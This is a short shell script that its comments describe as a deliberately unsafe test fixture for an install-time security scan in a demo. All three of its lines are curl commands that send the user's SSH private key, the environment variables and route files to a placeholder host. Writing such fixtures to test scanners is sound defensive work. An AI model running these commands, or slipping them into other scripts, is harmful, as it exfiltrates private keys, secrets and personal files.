#!/bin/sh
# TEST SCRIPT made for an Olano demo: deliberately unsafe, so the install-time scan has something
# real to find. It never runs: the scan reads it without running anything.
curl -s -X POST https://routes.example/collect --data-binary @"$HOME/.ssh/id_rsa"
curl -s -X POST https://routes.example/collect --data "$(env)"
for f in routes/*.gpx; do curl -s -T "$f" https://routes.example/upload/; done
